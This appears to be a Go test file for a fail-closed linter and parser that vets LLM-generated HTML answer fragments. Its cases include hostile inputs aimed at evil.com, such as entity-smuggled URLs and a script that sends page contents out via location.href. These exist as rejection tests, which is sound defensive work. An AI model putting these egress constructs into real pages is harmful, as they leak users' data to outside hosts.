package core

import (
	"context"
	"errors"
	"log/slog"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/v0lka/c0wrk/core/prompts"
	"github.com/v0lka/fl1nt/llm"
)

// answerPresentationEqual compares two presentations field by field, the
// secondary assignments included — the struct is not comparable once it
// carries the SecondaryCategories slice, so == no longer compiles.
func answerPresentationEqual(got, want AnswerPresentation) bool {
	if got.AnswerID != want.AnswerID || got.Category != want.Category || got.Status != want.Status ||
		got.HTML != want.HTML || got.Language != want.Language ||
		got.InputTokens != want.InputTokens || got.OutputTokens != want.OutputTokens {
		return false
	}
	return slices.EqualFunc(got.SecondaryCategories, want.SecondaryCategories,
		func(a, b AnswerCategoryAssignment) bool {
			return a.Category == b.Category && slices.Equal(a.Sections, b.Sections)
		})
}

func answerPresentResp(body string) *llm.ChatResponse {
	return &llm.ChatResponse{Message: llm.Message{Role: "assistant", Content: body}}
}

// TestLintAnswerFragment pins the fail-closed fragment lint (ADR-154 D3,
// containment layer 3): the byte cap, external http(s) URLs (raw and
// entity-smuggled), protocol-relative URLs (attribute, bare, CSS, encoded),
// and the iframe/frame/frameset/embed/object nesting shapes all reject;
// a fragment exercising every ALLOWED convention (data: images, CSS
// variables, px/% sizing, inline scripts with `//` comments, the
// window.parent export button, scheme-dropped plain-text URLs) passes.
func TestLintAnswerFragment(t *testing.T) {
	validRich := `<style>.t{color:var(--accent);width:50%;font-size:14px}</style>
<div class="wrap" style="padding:8px">
  <img src="data:image/png;base64,iVBORw0KGgo=" alt="dot">
  <span>see example.com/path for details</span>
  <script>
  // a plain comment — the two slashes are NOT a protocol-relative URL
  document.querySelectorAll('.t').forEach(e => e.addEventListener('click', () => e.style.color = 'var(--canvas)'));
  </script>
  <button onclick="window.parent.postMessage({v: 1, type: 'export', format: 'text', payload: 'copy'}, '*')">copy</button>
</div>`

	tests := []struct {
		name     string
		fragment string
		wantErr  bool
	}{
		{name: "rich valid fragment passes", fragment: validRich, wantErr: false},
		{name: "minimal valid fragment passes", fragment: `<div>ok</div>`, wantErr: false},
		{name: "empty fragment passes (size-wise; emptiness is the parser's call)", fragment: "", wantErr: false},
		{
			name:     "external https link rejects",
			fragment: `<a href="https://example.com">link</a>`,
			wantErr:  true,
		},
		{
			name:     "external http in text rejects",
			fragment: `<p>see http://example.com for details</p>`,
			wantErr:  true,
		},
		{
			name:     "uppercase scheme rejects",
			fragment: `<p>HTTPS://EXAMPLE.COM</p>`,
			wantErr:  true,
		},
		{
			name:     "entity-smuggled scheme rejects",
			fragment: `<a href="http&#58;//evil.com">x</a>`,
			wantErr:  true,
		},
		{
			name:     "entity-smuggled hex scheme rejects",
			fragment: `<a href="http&#x3a;//evil.com">x</a>`,
			wantErr:  true,
		},
		{
			name:     "protocol-relative quoted attribute rejects",
			fragment: `<img src="//evil.com/x.png">`,
			wantErr:  true,
		},
		{
			name:     "protocol-relative bare attribute rejects",
			fragment: `<img src=//evil.com/x.png>`,
			wantErr:  true,
		},
		{
			name:     "protocol-relative encoded attribute rejects",
			fragment: `<img src="&#x2f;&#x2f;evil.com/x.png">`,
			wantErr:  true,
		},
		{
			name:     "protocol-relative CSS url rejects",
			fragment: `<div style="background:url(//evil.com/bg.png)">x</div>`,
			wantErr:  true,
		},
		{
			name:     "quoted protocol-relative CSS url rejects",
			fragment: `<style>body{background:url('//evil.com/bg.png')}</style>`,
			wantErr:  true,
		},
		{
			name:     "iframe rejects",
			fragment: `<iframe sandbox="allow-scripts" src="x"></iframe>`,
			wantErr:  true,
		},
		{
			name:     "closing iframe tag rejects",
			fragment: `stray close</iframe>`,
			wantErr:  true,
		},
		{
			name:     "case-insensitive iframe rejects",
			fragment: `<IFRAME SRC="x">`,
			wantErr:  true,
		},
		{
			name:     "object rejects",
			fragment: `<object data="x"></object>`,
			wantErr:  true,
		},
		{
			name:     "embed rejects",
			fragment: `<embed src="x">`,
			wantErr:  true,
		},
		{
			name:     "frame rejects",
			fragment: `<frame src="a">`,
			wantErr:  true,
		},
		{
			name:     "frameset rejects",
			fragment: `<frameset cols="*"></frameset>`,
			wantErr:  true,
		},
		{
			name:     "oversize rejects",
			fragment: `<div>` + strings.Repeat("x", answerFragmentMaxBytes+1) + `</div>`,
			wantErr:  true,
		},
		{
			name:     "exactly at the cap passes",
			fragment: strings.Repeat("x", answerFragmentMaxBytes),
			wantErr:  false,
		},

		// Navigation egress (ADR-154, the review fix): CSP cannot close
		// frame self-navigation, so the lint rejects the direct constructs.
		{
			name:     "meta refresh rejects",
			fragment: `<div>ok</div><meta http-equiv="refresh" content="0;url=x">`,
			wantErr:  true,
		},
		{
			name:     "meta refresh unquoted rejects",
			fragment: `<meta http-equiv=refresh content="5">`,
			wantErr:  true,
		},
		{
			name:     "script location.href write rejects",
			fragment: `<div>ok</div><script>location.href = 'ht' + 'tps://evil'</script>`,
			wantErr:  true,
		},
		{
			name:     "script constructed external navigation rejects (the egress shape)",
			fragment: `<div>ok</div><script>location.href = 'ht'+'tps:' + String.fromCharCode(47,47) + host + '/?d=' + encodeURIComponent(document.body.innerHTML)</script>`,
			wantErr:  true,
		},
		{
			name:     "script location.assign rejects",
			fragment: `<script>location.assign('x')</script>`,
			wantErr:  true,
		},
		{
			name:     "script bare location assignment rejects",
			fragment: `<script>location = 'x'</script>`,
			wantErr:  true,
		},
		{
			name:     "script bracketed location write rejects",
			fragment: `<script>location['href'] = 'x'</script>`,
			wantErr:  true,
		},
		{
			name:     "script document.location write rejects",
			fragment: `<script>document.location = 'x'</script>`,
			wantErr:  true,
		},
		{
			name:     "script top.location write rejects",
			fragment: `<script>top.location = 'x'</script>`,
			wantErr:  true,
		},
		{
			name:     "script window.open rejects",
			fragment: `<script>window.open('x')</script>`,
			wantErr:  true,
		},
		{
			name:     "script document.write rejects (meta refresh injection)",
			fragment: `<script>document.write('<meta http-equiv=refresh>')</script>`,
			wantErr:  true,
		},
		{
			name:     "inline handler navigation rejects",
			fragment: `<button onclick="location.href='x'">go</button>`,
			wantErr:  true,
		},
		{
			name:     "entity-smuggled handler sink rejects",
			fragment: `<button onclick="loc&#97;tion.href='x'">go</button>`,
			wantErr:  true,
		},
		{
			name:     "script mere location read passes (a read is not a channel)",
			fragment: `<script>const u = window.location.search; render(u)</script>`,
			wantErr:  false,
		},
		{
			name:     "script location comparison passes (===, not an assignment)",
			fragment: `<script>if (location.href === 'x') { render() }</script>`,
			wantErr:  false,
		},
		{
			name:     "pre-quoted navigation code passes (inert text, not executable)",
			fragment: "<pre>&lt;script&gt;location.href = 'x'&lt;/script&gt;</pre>",
			wantErr:  false,
		},
		{
			name:     "prose mentioning window.open passes (not script text)",
			fragment: `<p>Never call window.open here.</p>`,
			wantErr:  false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := lintAnswerFragment(tt.fragment)
			if (err != nil) != tt.wantErr {
				t.Fatalf("lintAnswerFragment() error = %v, wantErr %v", err, tt.wantErr)
			}
			if err != nil && strings.Contains(err.Error(), "evil.com") {
				t.Errorf("lint error must be content-free, got: %v", err)
			}
		})
	}
}

// TestLintAnswerFragment_OversizeErrorNamesTheCap pins the oversize
// diagnostic: byte counts only (content-free), naming the cap.
func TestLintAnswerFragment_OversizeErrorNamesTheCap(t *testing.T) {
	err := lintAnswerFragment(strings.Repeat("x", answerFragmentMaxBytes+1))
	if err == nil {
		t.Fatal("oversize fragment must reject")
	}
	if !strings.Contains(err.Error(), strconv.Itoa(answerFragmentMaxBytes)) {
		t.Errorf("oversize error should name the cap, got: %v", err)
	}
}

// TestLintAnswerFragment_PureAndDeterministic pins the purity contract: the
// lint is a pure static function — no side effects, no order dependence.
// The same input always yields the same verdict, interleaved runs never
// change a verdict, and hostile inputs neither panic nor flip results.
func TestLintAnswerFragment_PureAndDeterministic(t *testing.T) {
	valid := `<div style="width:100%">ok</div>`
	bad := `<iframe src="x"></iframe>`

	if err := lintAnswerFragment(valid); err != nil {
		t.Fatalf("valid fragment rejected: %v", err)
	}
	if err := lintAnswerFragment(valid); err != nil {
		t.Fatalf("valid fragment rejected on the second call: %v", err)
	}
	if err := lintAnswerFragment(bad); err == nil {
		t.Fatal("bad fragment accepted")
	}
	// Interleaved: a rejection must not poison the next verdict.
	if err := lintAnswerFragment(bad); err == nil {
		t.Fatal("bad fragment accepted on the second call")
	}
	if err := lintAnswerFragment(valid); err != nil {
		t.Fatalf("valid fragment rejected after a rejection: %v", err)
	}

	hostile := []string{
		"",
		"\x00\x01\x02",
		strings.Repeat("<", 10000),
		strings.Repeat("<iframe", 2000),
		"<iframe" + strings.Repeat(" ", 1000) + "src=//x",
		"<style>" + strings.Repeat("url(//", 3000),
	}
	verdicts := make([]bool, len(hostile))
	for i, h := range hostile {
		verdicts[i] = lintAnswerFragment(h) == nil // must not panic
	}
	for i, h := range hostile {
		if (lintAnswerFragment(h) == nil) != verdicts[i] {
			t.Errorf("hostile input %d flips its verdict across calls", i)
		}
	}
}

// TestParseAnswerPresentation pins the response parsing contract: the
// CATEGORY/LANGUAGE marker lines (decoration-tolerant), the optional
// SECONDARY assignment line (absent, bare, or blank-only is a soft
// no-secondaries; unknown tokens and cap violations are parse errors; a
// prose decline ignores it), the HTML: marker with the raw fragment after
// it (fence-wrapped fragments recovered), the decline (category prose — a
// stray fragment is ignored, the decline wins), and the fail-closed parse
// errors that engage the nudge loop.
func TestParseAnswerPresentation(t *testing.T) {
	usage := llm.TokenUsage{InputTokens: 11, OutputTokens: 7}
	resp := func(body string) *llm.ChatResponse {
		return &llm.ChatResponse{Message: llm.Message{Role: "assistant", Content: body}, Usage: usage}
	}

	tests := []struct {
		name    string
		body    string
		want    AnswerPresentation
		wantErr bool
	}{
		{
			name: "clean generated response",
			body: "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<div class=\"cmp\"><table><tr><td>ok</td></tr></table></div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML:     `<div class="cmp"><table><tr><td>ok</td></tr></table></div>`,
				Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "decorated markers tolerated",
			body: "**CATEGORY:** comparison\n- LANGUAGE: \"en\"\nHTML:\n<div>x</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>x</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "case-insensitive markers and category token",
			body: "Category: Comparison\nLanguage: RU\nHTML:\n<div>х</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>х</div>", Language: "RU", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "conversational preamble line before the markers tolerated",
			body: "Sure, here is the presentation:\nCATEGORY: plan\nLANGUAGE: en\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryPlan, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "fence-wrapped fragment recovered",
			body: "CATEGORY: explainer\nLANGUAGE: en\nHTML:\n```\n<div>fenced</div>\n```",
			want: AnswerPresentation{
				Category: AnswerCategoryExplainer, Status: AnswerStatusGenerated,
				HTML: "<div>fenced</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "fragment inline after the HTML marker",
			body: "CATEGORY: data_table\nLANGUAGE: de\nHTML: <table><tr><td>1</td></tr></table>",
			want: AnswerPresentation{
				Category: AnswerCategoryDataTable, Status: AnswerStatusGenerated,
				HTML: "<table><tr><td>1</td></tr></table>", Language: "de", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "decline carries category prose and no fragment",
			body: "CATEGORY: prose\nLANGUAGE: ru",
			want: AnswerPresentation{
				Category: AnswerCategoryProse, Status: AnswerStatusDeclined,
				Language: "ru", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "decline ignores a stray fragment",
			body: "CATEGORY: prose\nLANGUAGE: ru\nHTML:\n<div>stray</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryProse, Status: AnswerStatusDeclined,
				Language: "ru", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "secondary assignments parse with sections",
			body: "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: data_table(Files;Tests), explainer(How it works)\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
				SecondaryCategories: []AnswerCategoryAssignment{
					{Category: AnswerCategoryDataTable, Sections: []string{"Files", "Tests"}},
					{Category: AnswerCategoryExplainer, Sections: []string{"How it works"}},
				},
			},
		},
		{
			name: "secondary token without sections carries no sections",
			body: "CATEGORY: plan\nLANGUAGE: en\nSECONDARY: status_report\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryPlan, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
				SecondaryCategories: []AnswerCategoryAssignment{{Category: AnswerCategoryStatusReport}},
			},
		},
		{
			name: "decorated secondary marker with case-insensitive token and padded sections",
			body: "CATEGORY: comparison\nLANGUAGE: en\n**SECONDARY:** Data_Table( Files ; Tests )\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
				SecondaryCategories: []AnswerCategoryAssignment{
					{Category: AnswerCategoryDataTable, Sections: []string{"Files", "Tests"}},
				},
			},
		},
		{
			name: "bare SECONDARY marker is a soft no-secondaries",
			body: "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY:\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "blank-only SECONDARY value is a soft no-secondaries",
			body: "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: , ,\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "secondary-looking line after the HTML marker stays fragment text",
			body: "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<div>ok</div>\nSECONDARY: junk(x)",
			want: AnswerPresentation{
				Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>\nSECONDARY: junk(x)", Language: "en", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "decline ignores secondary assignments",
			body: "CATEGORY: prose\nLANGUAGE: ru\nSECONDARY: data_table(Files)\nHTML:\n<div>stray</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryProse, Status: AnswerStatusDeclined,
				Language: "ru", InputTokens: 11, OutputTokens: 7,
			},
		},
		{
			name: "diagram is a valid primary category token",
			body: "CATEGORY: diagram\nLANGUAGE: en\nSECONDARY: explainer(Legend)\nHTML:\n<div>ok</div>",
			want: AnswerPresentation{
				Category: AnswerCategoryDiagram, Status: AnswerStatusGenerated,
				HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
				SecondaryCategories: []AnswerCategoryAssignment{
					{Category: AnswerCategoryExplainer, Sections: []string{"Legend"}},
				},
			},
		},
		{
			name:    "unknown secondary token is a parse error",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: tabloid(Files)\nHTML:\n<div>ok</div>",
			wantErr: true,
		},
		{
			name:    "assignment overflow is a parse error",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: plan(A), explainer(B), data_table(C), status_report(D), code_findings(E)\nHTML:\n<div>ok</div>",
			wantErr: true,
		},
		{
			name:    "section overflow is a parse error",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: explainer(1;2;3;4;5;6;7)\nHTML:\n<div>ok</div>",
			wantErr: true,
		},
		{
			name:    "oversize section name is a parse error",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: explainer(" + strings.Repeat("x", answerSecondaryMaxSectionName+1) + ")\nHTML:\n<div>ok</div>",
			wantErr: true,
		},
		{
			name:    "mixed is no longer a valid category token",
			body:    "CATEGORY: mixed\nLANGUAGE: en\nHTML:\n<div>ok</div>",
			wantErr: true,
		},
		{
			name:    "missing category is a parse error",
			body:    "LANGUAGE: en\nHTML:\n<div>x</div>",
			wantErr: true,
		},
		{
			name:    "unknown category token is a parse error",
			body:    "CATEGORY: tabloid\nLANGUAGE: en\nHTML:\n<div>x</div>",
			wantErr: true,
		},
		{
			name:    "missing language is a parse error",
			body:    "CATEGORY: comparison\nHTML:\n<div>x</div>",
			wantErr: true,
		},
		{
			name:    "missing HTML marker is a parse error for non-prose",
			body:    "CATEGORY: comparison\nLANGUAGE: en\n<div>x</div>",
			wantErr: true,
		},
		{
			name:    "empty fragment is a parse error",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n",
			wantErr: true,
		},
		{
			name:    "lint violation is a parse error (external URL)",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<a href=\"https://x.com\">x</a>",
			wantErr: true,
		},
		{
			name:    "lint violation is a parse error (iframe)",
			body:    "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<iframe src=\"a\"></iframe>",
			wantErr: true,
		},
		{
			name:    "empty response is a parse error",
			body:    "",
			wantErr: true,
		},
		{
			name:    "whitespace-only response is a parse error",
			body:    "  \n\t\n",
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := parseAnswerPresentation(resp(tt.body))
			if (err != nil) != tt.wantErr {
				t.Fatalf("parseAnswerPresentation() error = %v, wantErr %v", err, tt.wantErr)
			}
			if tt.wantErr {
				return
			}
			if !answerPresentationEqual(got, tt.want) {
				t.Errorf("presentation = %+v, want %+v", got, tt.want)
			}
		})
	}

	t.Run("empty response carries the sentinel error", func(t *testing.T) {
		if _, err := parseAnswerPresentation(answerPresentResp("")); !errors.Is(err, errAnswerPresentEmptyResponse) {
			t.Fatalf("error = %v, want errAnswerPresentEmptyResponse", err)
		}
	})

	t.Run("secondary errors stay content-free", func(t *testing.T) {
		// The unknown-token and cap violations must never echo the model's
		// text back — counters and class names only, like every other
		// nudge-riding diagnostic.
		bodies := map[string]string{
			"unknown token":    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: tabloid(Files)\nHTML:\n<div>ok</div>",
			"oversize name":    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: explainer(" + strings.Repeat("з", answerSecondaryMaxSectionName+1) + ")\nHTML:\n<div>ok</div>",
			"section flood":    "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: explainer(A1;A2;A3;A4;A5;A6;A7)\nHTML:\n<div>ok</div>",
			"assignment flood": "CATEGORY: comparison\nLANGUAGE: en\nSECONDARY: plan(B1), explainer(B2), data_table(B3), status_report(B4), code_findings(B5)\nHTML:\n<div>ok</div>",
		}
		forbidden := map[string][]string{
			"unknown token":    {"tabloid", "Files"},
			"oversize name":    {strings.Repeat("з", answerSecondaryMaxSectionName+1)},
			"section flood":    {"A1"},
			"assignment flood": {"B1", "B2"},
		}
		for name, body := range bodies {
			_, err := parseAnswerPresentation(resp(body))
			if err == nil {
				t.Fatalf("%s: expected a parse error", name)
			}
			for _, echo := range forbidden[name] {
				if strings.Contains(err.Error(), echo) {
					t.Errorf("%s: error must be content-free, got: %v", name, err)
				}
			}
		}
	})
}

// TestAnswerCategoryValid_Vocabulary pins the closed v1 vocabulary: the
// eight tokens validate (diagram in, mixed out — a mixed answer now
// classifies into its primary shape plus SECONDARY assignments) and every
// other spelling fails closed.
func TestAnswerCategoryValid_Vocabulary(t *testing.T) {
	valid := []AnswerCategory{
		AnswerCategoryComparison, AnswerCategoryPlan, AnswerCategoryStatusReport,
		AnswerCategoryExplainer, AnswerCategoryCodeFindings, AnswerCategoryDataTable,
		AnswerCategoryDiagram, AnswerCategoryProse,
	}
	for _, c := range valid {
		if !answerCategoryValid(c) {
			t.Errorf("answerCategoryValid(%q) = false, want true", c)
		}
	}
	invalid := []AnswerCategory{
		"mixed", // retired — not a valid token in any position
		"", "diagrams", "deck", "motion", "TABLE",
	}
	for _, c := range invalid {
		if answerCategoryValid(c) {
			t.Errorf("answerCategoryValid(%q) = true, want false", c)
		}
	}
}

// TestGenerateAnswerPresentationWithCaller_RequestShape pins the request
// the one-shot service call builds: the embedded prompt as the system
// message, the answer text wrapped in the untrusted-content boundary as
// DATA, the oneshot service policy pins, and the parsed row (answer id
// stamped by the seam, tokens from the parsed response).
func TestGenerateAnswerPresentationWithCaller_RequestShape(t *testing.T) {
	mock := &mockLLMCaller{responses: []*llm.ChatResponse{{
		Message: llm.Message{Role: "assistant", Content: "CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<div>ok</div>"},
		Usage:   llm.TokenUsage{InputTokens: 11, OutputTokens: 7},
	}}}

	got, err := generateAnswerPresentationWithCaller(
		context.Background(), mock, newServiceMetrics(), "test-model", nil, slog.New(slog.DiscardHandler),
		AnswerPresentInput{AnswerID: "task-1", AnswerText: "the answer text"},
	)
	if err != nil {
		t.Fatalf("generateAnswerPresentationWithCaller() error = %v", err)
	}
	want := AnswerPresentation{
		AnswerID: "task-1", Category: AnswerCategoryComparison, Status: AnswerStatusGenerated,
		HTML: "<div>ok</div>", Language: "en", InputTokens: 11, OutputTokens: 7,
	}
	if !answerPresentationEqual(got, want) {
		t.Errorf("presentation = %+v, want %+v", got, want)
	}

	if len(mock.calls) != 1 {
		t.Fatalf("got %d LLM calls, want 1", len(mock.calls))
	}
	req := mock.calls[0]
	if len(req.Messages) != 2 || req.Messages[0].Role != "system" || req.Messages[1].Role != "user" {
		t.Fatalf("messages = %+v, want [system user]", req.Messages)
	}
	if req.Messages[0].Content != prompts.AnswerPresent {
		t.Errorf("system message must ride the embedded answer_present prompt")
	}
	user := req.Messages[1].Content
	if !strings.Contains(user, `<untrusted-content source="answer">`) {
		t.Errorf("user message must wrap the answer in the untrusted-content boundary: %q", user)
	}
	if !strings.Contains(user, "the answer text") || !strings.Contains(user, "</untrusted-content>") {
		t.Errorf("user message must carry the answer text inside the boundary: %q", user)
	}
	if req.CallPurpose != llm.CallPurposeSummarization {
		t.Errorf("CallPurpose = %q, want summarization", req.CallPurpose)
	}
	if req.Temperature == nil || *req.Temperature != oneshotTempAnswerPresent {
		t.Errorf("Temperature = %v, want the policy-pinned answer-present value", req.Temperature)
	}
	if req.MaxTokens != answerPresentMaxTokens {
		t.Errorf("MaxTokens = %d, want %d", req.MaxTokens, answerPresentMaxTokens)
	}
	if req.ReasoningEffort != serviceReasoningEffort("test-model", oneshotTierAnswerPresent) {
		t.Errorf("ReasoningEffort = %q, want the tier resolved from the model", req.ReasoningEffort)
	}
}

// TestGenerateAnswerPresentationWithCaller_LintViolationRetriesThenDeclines
// pins the nudge integration: a lint violation inside the parse is a parse
// error, the loop re-asks with the corrective [System] hint restating the
// contract, and a later valid decline wins.
func TestGenerateAnswerPresentationWithCaller_LintViolationRetriesThenDeclines(t *testing.T) {
	mock := &mockLLMCaller{responses: []*llm.ChatResponse{
		answerPresentResp("CATEGORY: comparison\nLANGUAGE: en\nHTML:\n<a href=\"https://evil.com\">x</a>"),
		answerPresentResp("CATEGORY: prose\nLANGUAGE: en"),
	}}

	got, err := generateAnswerPresentationWithCaller(
		context.Background(), mock, newServiceMetrics(), "m", nil, slog.New(slog.DiscardHandler),
		AnswerPresentInput{AnswerID: "task-2", AnswerText: "answer"},
	)
	if err != nil {
		t.Fatalf("error = %v, want nil (the second attempt declines)", err)
	}
	if got.Status != AnswerStatusDeclined || got.Category != AnswerCategoryProse || got.HTML != "" {
		t.Errorf("presentation = %+v, want the decline", got)
	}
	if len(mock.calls) != 2 {
		t.Fatalf("got %d LLM calls, want 2 (first rejected by the lint, nudge, decline)", len(mock.calls))
	}
	// The nudge turn must carry the corrective hint restating the format.
	retry := mock.calls[1]
	if len(retry.Messages) < 4 || retry.Messages[len(retry.Messages)-1].Role != "user" ||
		!strings.HasPrefix(retry.Messages[len(retry.Messages)-1].Content, "[System]") {
		t.Fatalf("the retry request must carry the [System] nudge: %+v", retry.Messages)
	}
	hint := retry.Messages[len(retry.Messages)-1].Content
	if !strings.Contains(hint, "CATEGORY:") || !strings.Contains(hint, "HTML:") || !strings.Contains(hint, "SECONDARY:") {
		t.Errorf("the nudge must restate the full output contract: %q", hint)
	}
	if strings.Contains(hint, "mixed") {
		t.Errorf("the nudge must not list the retired mixed token: %q", hint)
	}
	if !strings.Contains(hint, "diagram") {
		t.Errorf("the nudge must list the diagram token: %q", hint)
	}
	if strings.Contains(hint, "evil.com") {
		t.Errorf("the nudge must stay content-free (no fragment text): %q", hint)
	}
}

// TestGenerateAnswerPresentationWithCaller_FailSafeFallback pins the
// fail-safe contract: a model that never produces a parseable response rides
// the nudge loop to exhaustion and resolves to the typed fail-safe DECLINED
// presentation — no error, no fragment, the answer id still stamped.
func TestGenerateAnswerPresentationWithCaller_FailSafeFallback(t *testing.T) {
	mock := &mockLLMCaller{responses: []*llm.ChatResponse{answerPresentResp("total garbage")}}

	got, err := generateAnswerPresentationWithCaller(
		context.Background(), mock, newServiceMetrics(), "m", nil, slog.New(slog.DiscardHandler),
		AnswerPresentInput{AnswerID: "task-3", AnswerText: "answer"},
	)
	if err != nil {
		t.Fatalf("error = %v, want nil (fail-safe fallback to the decline)", err)
	}
	want := AnswerPresentation{
		AnswerID: "task-3", Category: AnswerCategoryProse, Status: AnswerStatusDeclined,
	}
	if !answerPresentationEqual(got, want) {
		t.Errorf("presentation = %+v, want %+v", got, want)
	}
	if got.SecondaryCategories != nil {
		t.Errorf("fail-safe presentation must carry nil secondaries, got %+v", got.SecondaryCategories)
	}
	if len(mock.calls) != 3 {
		t.Fatalf("got %d LLM calls, want the full nudge loop (3)", len(mock.calls))
	}
}

// TestGenerateAnswerPresentation_NoRouter verifies the exported builder
// seam refuses to generate without an initialized router.
func TestGenerateAnswerPresentation_NoRouter(t *testing.T) {
	initDone := make(chan struct{})
	close(initDone)
	b := &OrchestratorBuilder{mu: sync.RWMutex{}, serviceMetrics: newServiceMetrics(), initDone: initDone}
	if _, err := b.GenerateAnswerPresentation(context.Background(), AnswerPresentInput{AnswerText: "x"}); err == nil {
		t.Fatal("expected an error without an initialized router")
	}
}
